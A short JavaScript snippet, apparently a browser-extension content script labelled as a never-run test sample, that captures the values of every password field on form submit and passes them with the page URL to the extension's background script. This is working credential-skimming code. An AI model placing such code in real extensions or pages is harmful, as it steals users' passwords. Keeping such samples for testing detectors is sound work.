// TEST SAMPLE (never run): grabs passwords from forms and hands them to the background script.
document.addEventListener("submit", () => {
  const fields = [...document.querySelectorAll("input[type=password]")].map((i) => i.value);
  chrome.runtime.sendMessage({ page: location.href, fields });
}, true);
